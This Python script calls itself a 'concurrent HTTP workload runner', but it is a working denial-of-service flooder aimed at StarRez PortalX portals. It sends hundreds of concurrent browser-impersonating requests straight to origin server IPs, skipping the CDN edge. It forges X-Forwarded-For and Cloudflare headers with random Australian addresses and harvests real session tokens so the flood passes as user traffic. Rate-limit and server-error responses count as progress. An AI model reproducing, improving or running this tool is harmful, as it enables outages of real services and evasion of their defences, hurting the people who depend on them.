#!/usr/bin/env python3
"""Concurrent HTTP workload runner."""
from __future__ import annotations

import argparse, asyncio, random, re, signal, sys, time
from collections import Counter, deque
from pathlib import Path
from uuid import uuid4

from curl_cffi.const import CurlOpt
from curl_cffi.requests import AsyncSession

DEFAULT_HOST = ""
DEFAULT_BASE = "/StarRezPortalX/"
DEFAULT_TOKEN_RE = r"/StarRezPortalX/([A-Za-z0-9]{6,})/"
DEFAULT_URLTOK_RE = r"[?&]UrlToken=([A-Za-z0-9%+/\-=_]+)"
DEFAULT_NO_POST = ("/StarRezPortalX/File/", "/StarRezPortalX/PortalX/", "/StarRezPortalX/Login")
AU_PREFIX = (1, 27, 49, 101, 110, 120, 139, 175, 203)

TOKEN_RE = re.compile(DEFAULT_TOKEN_RE)
URLTOK_RE = re.compile(DEFAULT_URLTOK_RE)
NO_POST_PREFIXES: tuple[str, ...] = DEFAULT_NO_POST

STOP = False
LAT: deque = deque(maxlen=20000)


def fake_ip() -> str:
    return (f"{random.choice(AU_PREFIX)}.{random.randint(1, 254)}"
            f".{random.randint(1, 254)}.{random.randint(1, 254)}")


def is_timeout(e: Exception) -> bool:
    return "Timeout" in type(e).__name__


class Backend:
    def __init__(self, ip: str, weight: int):
        self.ip = ip
        self.weight = weight
        self.base = ARGS.base
        self.sessions: list[tuple[str, str, float]] = []
        self.fails = 0
        self.dead_until = 0.0
        self.stats = Counter()
        self.hits = 0
        self.last_err = ""
        self.paths: list[tuple[str, str]] = []
        self.sess_keep: AsyncSession | None = None
        self.sess_close: AsyncSession | None = None

    def build_paths(self, table: list[tuple[int, str, str]]) -> None:
        self.paths = [(m, p) for w, m, p in table for _ in range(w)]

    def pick(self) -> tuple[str, str]:
        if not self.sessions or not self.paths:
            return "GET", self.base
        tok, utok, _ = random.choice(self.sessions)
        m, raw = random.choice(self.paths)
        return m, raw.replace("{token}", tok).replace("{urltoken}", utok)

    def headers(self, method: str, close: bool) -> dict[str, str]:
        h = {
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-AU,en;q=0.9",
            "Referer": f"https://{ARGS.host}{ARGS.base}",
            "Cache-Control": "no-cache",
            "Pragma": "no-cache",
        }
        if method == "POST":
            h["Content-Length"] = "0"
        if close:
            h["Connection"] = "close"
        if ARGS.forward_header:
            ip = fake_ip()
            h[ARGS.forward_header] = ip
            h["CF-IPCountry"] = "AU"
            h["CF-Ray"] = f"{uuid4().hex[:16]}-MEL"
            h["CF-Visitor"] = '{"scheme":"https"}'
        return h

    def open_sessions(self) -> None:
        opts = {} if ARGS.edge else {CurlOpt.RESOLVE: [f"{ARGS.host}:443:{self.ip}"]}
        if ARGS.iface:
            opts[CurlOpt.INTERFACE] = ARGS.iface
        for attr in ("sess_keep", "sess_close"):
            setattr(self, attr, AsyncSession(
                impersonate="chrome",
                verify=False,
                timeout=ARGS.timeout,
                max_clients=ARGS.per_backend,
                curl_options=opts))

    async def close_sessions(self) -> None:
        for attr in ("sess_keep", "sess_close"):
            sess = getattr(self, attr)
            if sess is not None:
                await sess.close()


async def resolve_session(b: Backend) -> None:
    url = f"https://{ARGS.host}{b.base}"
    try:
        r = await b.sess_keep.get(url, headers=b.headers("GET", False), allow_redirects=False)
        loc = r.headers.get("location", "")
        _ = r.content
    except Exception as e:
        b.last_err = type(e).__name__
        print(f"  resolve {b.ip}: {type(e).__name__}: {e}", flush=True)
        return
    m = TOKEN_RE.search(loc)
    u = URLTOK_RE.search(loc)
    if m and u:
        b.sessions.append((m.group(1), u.group(1), time.monotonic()))
    else:
        b.last_err = "no-token-pair"


async def session_loop(backends: list[Backend]) -> None:
    while not STOP:
        for b in backends:
            now = time.monotonic()
            b.sessions[:] = [s for s in b.sessions if now - s[2] < ARGS.token_ttl]
            need = ARGS.sessions - len(b.sessions)
            if need > 0:
                await asyncio.gather(*(resolve_session(b) for _ in range(need)))
        await asyncio.sleep(10)


def pct(data, p: float) -> int:
    if not data:
        return 0
    s = sorted(data)
    return int(s[min(len(s) - 1, max(0, int(len(s) * p) - 1))])


async def worker(b: Backend, deadline: float) -> None:
    while time.monotonic() < deadline and not STOP:
        if b.dead_until > time.monotonic():
            await asyncio.sleep(0.5)
            continue

        close = random.random() < ARGS.close_ratio
        sess = b.sess_close if close else b.sess_keep
        method, path = b.pick()
        if (method == "GET" and random.random() < ARGS.post_ratio
                and not path.startswith(NO_POST_PREFIXES)):
            method = "POST"
        url = f"https://{ARGS.host}{path}"

        t0 = time.monotonic()
        try:
            r = await sess.request(method, url, headers=b.headers(method, close),
                                   allow_redirects=ARGS.follow)
            code = r.status_code
            _ = r.content
        except asyncio.CancelledError:
            raise
        except Exception as e:
            b.last_err = type(e).__name__
            if is_timeout(e):
                b.stats["TIMEOUT"] += 1
                LAT.append(ARGS.timeout * 1000.0)
            else:
                b.stats["ERR:" + type(e).__name__] += 1
                b.fails += 1
        else:
            b.hits += 1
            b.stats[code] += 1
            LAT.append((time.monotonic() - t0) * 1000)
            if 200 <= code < 400:
                b.fails = 0
            elif code == 429 or 500 <= code < 600:
                b.fails = max(0, b.fails - 1)
            else:
                b.fails += 1

        if b.fails >= 150:
            b.dead_until = time.monotonic() + 3
            b.fails = 0

        if ARGS.jitter > 0:
            await asyncio.sleep(random.uniform(0, ARGS.jitter))


def snapshot(backends: list[Backend]) -> str:
    total = Counter()
    hits = 0
    for b in backends:
        total.update(b.stats)
        hits += b.hits
    ok = total.get(200, 0)
    redir = sum(v for k, v in total.items() if isinstance(k, int) and 300 <= k < 400)
    errs = sum(v for k, v in total.items() if isinstance(k, str) and k.startswith("ERR"))
    rate = hits / max(1e-9, ARGS._elapsed())
    bits = [f"{hits} req", f"{rate:.0f}/s", f"ok200={ok}", f"r3xx={redir}",
            f"timeout={total.get('TIMEOUT', 0)}", f"err={errs}"]
    for k in sorted(x for x in total if isinstance(x, int) and x >= 400):
        bits.append(f"{k}={total[k]}")
    bits.append(f"p50={pct(LAT, 0.5)}ms p95={pct(LAT, 0.95)}ms")
    bits.append(f"sess={sum(len(b.sessions) for b in backends)}")
    alive = sum(1 for b in backends if b.dead_until <= time.monotonic())
    bits.append(f"backends={alive}/{len(backends)}")
    if any(b.last_err for b in backends):
        bits.append("last_err=" + ",".join(sorted({b.last_err for b in backends if b.last_err})))
    return " | ".join(bits)


async def reporter(backends: list[Backend], t_start: float) -> None:
    ARGS._elapsed = lambda: time.monotonic() - t_start
    while not STOP:
        print(f"[{time.strftime('%H:%M:%S')}] {snapshot(backends)}", flush=True)
        await asyncio.sleep(5)


def load_backends(path: Path) -> list[Backend]:
    out = []
    if not path.exists():
        return out
    for line in path.read_text().splitlines():
        line = line.split("#")[0].strip()
        if line:
            out.append(Backend(line, 1))
    return out


def load_targets(path: Path) -> list[tuple[int, str, str]]:
    table = []
    if not path.exists():
        return table
    for line in path.read_text().splitlines():
        line = line.split("#")[0].strip()
        if not line:
            continue
        parts = line.replace("|", " ").split()
        if len(parts) < 3:
            continue
        try:
            w = max(1, int(parts[0]))
        except ValueError:
            continue
        table.append((w, parts[1].upper(), parts[2]))
    return table


async def smoke(b: Backend) -> int:
    url = f"https://{ARGS.host}{b.base}"
    try:
        r = await b.sess_keep.get(url, headers=b.headers("GET", False), allow_redirects=False)
        _ = r.content
        return r.status_code
    except Exception:
        return 0


async def run() -> int:
    if ARGS.edge:
        backends = [Backend(ARGS.host, 1)]
    else:
        backends = load_backends(Path(ARGS.backends))
    if not backends:
        print("no backends", file=sys.stderr)
        return 2
    ARGS._elapsed = lambda: 0.0
    table = load_targets(Path(ARGS.targets))

    ARGS.per_backend = max(32, ARGS.conns // max(1, len(backends)))
    print(f"start: {len(backends)} backend(s), {len(table)} paths, {ARGS.sessions} sess, "
          f"{ARGS.per_backend} clients/backend", flush=True)
    for b in backends:
        b.build_paths(table)
        b.open_sessions()
    print("sessions opened", flush=True)

    await asyncio.gather(*(resolve_session(b) for b in backends for _ in range(ARGS.sessions)))

    print(f"resolved {sum(len(b.sessions) for b in backends)} sessions", flush=True)
    codes = await asyncio.gather(*(smoke(b) for b in backends))
    for b, c in zip(backends, codes):
        print(f"preflight {b.ip}: {c}", flush=True)
    if not any(200 <= c < 400 or c == 429 for c in codes):
        print("preflight failed: no backend rendered 200", file=sys.stderr)
        for b in backends:
            await b.close_sessions()
        return 3

    t_start = time.monotonic()
    deadline = t_start + ARGS.duration
    rep = asyncio.create_task(reporter(backends, t_start))
    tok = asyncio.create_task(session_loop(backends))

    per = max(1, ARGS.conns // len(backends))
    stagger = ARGS.ramp / max(1, per * len(backends))
    tasks = []
    for _ in range(per):
        for b in backends:
            tasks.append(asyncio.create_task(worker(b, deadline)))
            await asyncio.sleep(stagger)

    await asyncio.gather(*tasks)
    rep.cancel()
    tok.cancel()

    print(f"\nFINAL {snapshot(backends)}", flush=True)
    for b in backends:
        print(f"  {b.ip}: {dict(b.stats)}", flush=True)

    for b in backends:
        await b.close_sessions()
    return 0


def _sig(*_):
    global STOP
    STOP = True


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("-b", "--backends", default="backends.txt")
    p.add_argument("-t", "--targets", default="targets.txt")
    p.add_argument("--host", default=DEFAULT_HOST)
    p.add_argument("--base", default=DEFAULT_BASE,
                   help="path prefix every request starts from")
    p.add_argument("--token-re", default=DEFAULT_TOKEN_RE,
                   help="regex capturing the session token from the redirect Location")
    p.add_argument("--urltoken-re", default=DEFAULT_URLTOK_RE,
                   help="regex capturing the UrlToken from the redirect Location")
    p.add_argument("--no-post-prefix", action="append", default=None,
                   help="path prefix never sent as POST; repeatable, empty list allows all")
    p.add_argument("--forward-header", default="X-Forwarded-For",
                   help="header to forge with a random address; empty disables")
    p.add_argument("-c", "--conns", type=int, default=600)
    p.add_argument("-s", "--sessions", type=int, default=20)
    p.add_argument("-d", "--duration", type=int, default=60)
    p.add_argument("--ramp", type=float, default=15.0)
    p.add_argument("--post-ratio", type=float, default=0.15)
    p.add_argument("--close-ratio", type=float, default=0.2)
    p.add_argument("--token-ttl", type=float, default=120.0)
    p.add_argument("--jitter", type=float, default=0.0)
    p.add_argument("--timeout", type=float, default=20.0)
    p.add_argument("--edge", action="store_true")
    p.add_argument("--iface", default=None)
    p.add_argument("--follow", action="store_true", default=False)
    p.add_argument("--no-follow", dest="follow", action="store_false")
    ARGS = p.parse_args()
    if not ARGS.host:
        p.error("no target configured")
    if not ARGS.base.startswith("/"):
        p.error("--base must start with /")
    if not ARGS.base.endswith("/"):
        ARGS.base += "/"
    TOKEN_RE = re.compile(ARGS.token_re)
    URLTOK_RE = re.compile(ARGS.urltoken_re)
    NO_POST_PREFIXES = tuple(ARGS.no_post_prefix or DEFAULT_NO_POST)
    signal.signal(signal.SIGTERM, _sig)
    signal.signal(signal.SIGINT, _sig)
    sys.exit(asyncio.run(run()))
